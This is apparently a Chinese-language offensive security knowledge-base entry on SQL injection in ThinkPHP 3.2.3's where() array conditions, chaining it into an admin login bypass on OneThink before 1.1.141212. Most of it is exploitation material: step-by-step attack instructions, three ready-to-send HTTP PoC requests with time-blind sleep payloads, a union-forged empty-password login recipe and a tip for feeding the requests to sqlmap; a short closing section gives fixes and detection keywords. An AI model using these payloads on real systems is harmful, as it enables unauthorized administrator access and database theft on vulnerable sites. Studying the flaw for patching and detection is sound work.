---
id: web-generic-sqli-thinkphp32-where-array-operator-unanchored-injection
title: ThinkPHP 3.2.3 where 数组运算符注入：IN/BETWEEN 正则未定界 + exp 分支直接拼接，OneThink 前台注入进后台
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-where-array-operator-unanchored-injection
tags:
- web
- php
- thinkphp
- onethink
- sqli
- where-array
- operator-injection
- time-blind
- login-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
affected_versions: < 1.1.141212
verification:
  verified_by: verifier-V994
  verified_at: '2026-11-21T18:18:30+08:00'
  notes: 已对照原文与关键图08/10/13/14核对：IN payload 延时4038ms、BETWEEN payload 延时2032ms，与原文 sleep(4)/sleep(2) 一致；图13 POST username[0]=exp&username[1]=) union select 1,2,空串,4,5,6,7,8,9,10,1--+ 且 password 为空，响应 登录成功 status 1，图14 SQL 显示 union select 11 列、第3列空串，确认 think_ucenter_md5 空密码加 union 伪造空 password 行的完整进后台链成立；parseWhereItem 未定界 preg_match IN/BETWEEN 与 exp 分支拼接描述与原文一致。affected_versions < 1.1.141212 与原文一致，保留。dedup_review 成立：既有 exp+黑名单绕过卡为不同入口与利用目标，本条核心是 IN/BETWEEN 未定界运算符注入加 OneThink 登录绕过，非同链，保留。其余11张图为过程截图，按图片预算策略性未读。未实际复现。
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp32-where-array-operator-unanchored-injection/
draft: false
kb_aliases:
- parseWhereItem 注入
- username[0]=exp
- username[]=in 注入
- BETWEEN 运算符注入
- OneThink 前台注入
- think_ucenter_md5 空密码
---

## 一句话结论

ThinkPHP 3.2.3 的 `where()` 接收数组条件时，`Db::parseWhereItem()` 用**未加定界符**的 `preg_match('/IN/i', $val[0])`、`/BETWEEN/i` 判断运算符，且 `exp` 分支把 `$val[1]` 原样拼进 SQL；业务代码把请求数组（如 `username[0]`/`username[1]`）直接传给 `where()` 时，攻击者可用 `username[0]=exp&username[1]=>(select ...)`、`username[]=in (...)`、`username[0]=BETWEEN ...` 注入任意 SQL，形成时间盲注/联合注入。OneThink < 1.1.141212 后台登录处即存在该注入，配合 `think_ucenter_md5('')===''` 的空密码逻辑与 union 伪造空 password 行可直接登录后台。

## 原理

- **数据流**：`Model::where($where)` 把数组 `$where` 合并进 `options['where']` → `find()` → `Db::select($options)` → `buildSelectSql` → `parseSql` → `parseWhere` → `parseWhereItem($key,$val)`。`$val` 来自客户端提交的数组，完全可控。
- **未定界正则**：`parseWhereItem()` 中 `preg_match('/IN/i', $val[0])`、`preg_match('/BETWEEN/i', $val[0])` 没有 `^...$` 锚定，只要 `$val[0]` 字符串中出现 `IN`/`BETWEEN` 即进入对应分支；运算符文本随后被 `strtoupper` 原样拼入 SQL（如 `$key.' '.strtoupper($val[0]).' ('.$zone.')'`），攻击者可把 `and (select ...)` 等片段塞进 `$val[0]`。
- **exp 分支**：`$val[0]` 为 `exp` 时，`$whereStr .= $key.' '.$val[1]`，`$val[1]` 直接作为表达式拼接，无引号/转义，等价于任意表达式注入。
- **实际 payload**（原文实测 SQL）：
  - `username[]=in ('')) and (select 1 from (select sleep(4))x)--+-&password=2&verify=0x401` → `... WHERE (`username` IN ('')) AND (SELECT 1 FROM (SELECT SLEEP(4))X)-- - () ) LIMIT 1`；
  - `username[0]=exp&username[1]=>(select 1 from (select sleep(3))x)&password=2&verify=0x401` → `... WHERE ((`username` > (select 1 from (select sleep(3))x)))`；
  - `username[0]=BETWEEN 1 and ( select 1 from (select sleep(2))x)))--+-&username[1]=...` → `... WHERE ((`username` BETWEEN 1 AND (SELECT 1 FROM (SELECT SLEEP(2))X)))-- - ...`。
- **登录绕过链**：OneThink 登录 `UcenterMemberModel::login()` 先 `$this->where(['username'=>$username])->find()`，再比较 `think_ucenter_md5($password, UC_AUTH_KEY) === $user['password']`。`think_ucenter_md5()` 对空字符串直接返回 `''`，因此提交空密码时比较值为 `''`；用注入（联合查询，该表 11 列）返回一行 `password` 为空串的伪造用户，即可通过密码校验并进入后台。原文据此在 OneThink < 1.1.141212 实现任意进后台。

## 触发条件

- 目标为 ThinkPHP 3.2.3 构建的应用（如 OneThink < 1.1.141212），且业务把请求数组直接传入 `where()`（常见于 `where($data)`、`where(I('post.'))`）。
- PHP 将 `username[0]=...` 解析为数组，`parseWhereItem` 按客户端提供的“运算符”分支处理。
- 数据库 MySQL；时间盲注或联合查询的回显/延时条件可观测。
- 登录逻辑存在“空密码哈希为空串”或类似可被伪造行绕过的比较缺陷。

## 利用步骤

1. 在登录/查询参数处提交数组形式，如 `username[0]=exp&username[1]=>(select 1 from (select sleep(3))x)`，观察是否延时，确认 `exp` 分支注入。
2. 或用 `username[]=in ('')) and (select 1 from (select sleep(4))x)--+-`、`username[0]=BETWEEN 1 and (...)--+-` 确认 IN/BETWEEN 分支。
3. 用时间盲注/联合查询注出管理员用户名与表结构；OneThink 登录表 `onethink_ucenter_member` 共 11 列。
4. 联合查询构造一行 `status>0`、`password=''` 的伪造用户（password 列填空串），提交空密码登录；`think_ucenter_md5('')===''` 成立，进入后台。
5. 复杂嵌套参数可用本地 Flask 参数转发脚本（把简化后的 `id` 参数重组成 `username[0]=exp` 请求）对接 sqlmap，等价于自定义 tamper。

## PoC

```http
# exp 表达式注入（时间盲注）
POST /index.php?s=/admin/public/login.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

act=verify&username[0]=exp&username[1]=>(select 1 from (select sleep(3))x)&password=2&verify=0x401
```

```http
# IN 分支注入
POST /index.php?s=/admin/public/login.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username[]=in ('')) and (select 1 from (select sleep(4))x)--+-&password=2&verify=0x401
```

```http
# BETWEEN 分支注入
POST /index.php?s=/admin/public/login.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username[0]=BETWEEN 1 and ( select 1 from (select sleep(2))x)))--+-&username[1]=&password=2&verify=0x401
```

```text
# 登录绕过要点：
# 1) 用联合查询返回 11 列、password 列为空串、status 非零的伪造行；
# 2) 登录时 password 提交空值，think_ucenter_md5('') 返回 ''，与伪造行 password='' 严格相等，登录成功。
```

## 变体与关联

- 变体：`$val[0]` 含 `IN`/`BETWEEN` 子串即可进入分支，可在运算符前后拼接任意 SQL；`exp` 分支更直接。
- 变体：同一 `parseWhereItem` 还支持 `EQ/NEQ/GT/EGT/LT/ELT/LIKE/EXP` 等，审计时关注所有把 `$val` 当运算符/表达式拼进 SQL 的分支。
- 关联：[[web-generic-sqli-thinkphp3-array-exp-union-blacklist-bypass]]（已覆盖 `name[0]=exp&name[1]=...` 原始表达式分支与 WAF 黑名单绕过；本条差异在于 IN/BETWEEN 分支利用的是**未定界的 `preg_match('/IN/i')`/`/BETWEEN/i`** 让运算符字符串本身可注入，并补充 OneThink 空密码登录绕过链）、[[web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection]]（table/field/join 等方法拼接）、[[web-generic-sqli-thinkphp3-order-array-key-value-injection]]（order 数组 key/value 注入）、[[web-generic-sqli-thinkphp32-aggregate-setinc-param-injection]]（聚合/setInc 参数拼接），同框架不同 sink。

## 检测与防御

- 升级 OneThink/ThinkPHP 到修复版本；对 `where()` 的运算符与字段名做白名单，不使用客户端数组作为条件。
- 控制器不要 `where(I('post.'))`/`where($data)` 直接透传；把请求参数当值绑定，运算符在服务端固定。
- 对以 `[` 形式提交的数组参数在入口层拒绝或强制字符串化，避免数组进入查询构造器。
- 登录校验不要出现“空输入直接返回空哈希”等短路逻辑，密码字段比较使用 password_hash/恒定时间比较。
- 检测：请求参数名含 `[0]`/`[]` 且值出现 `exp`、`in (`、`BETWEEN`、`sleep(` 等；登录接口响应时间异常；WAF 对数组参数与 SQL 关键字组合告警。
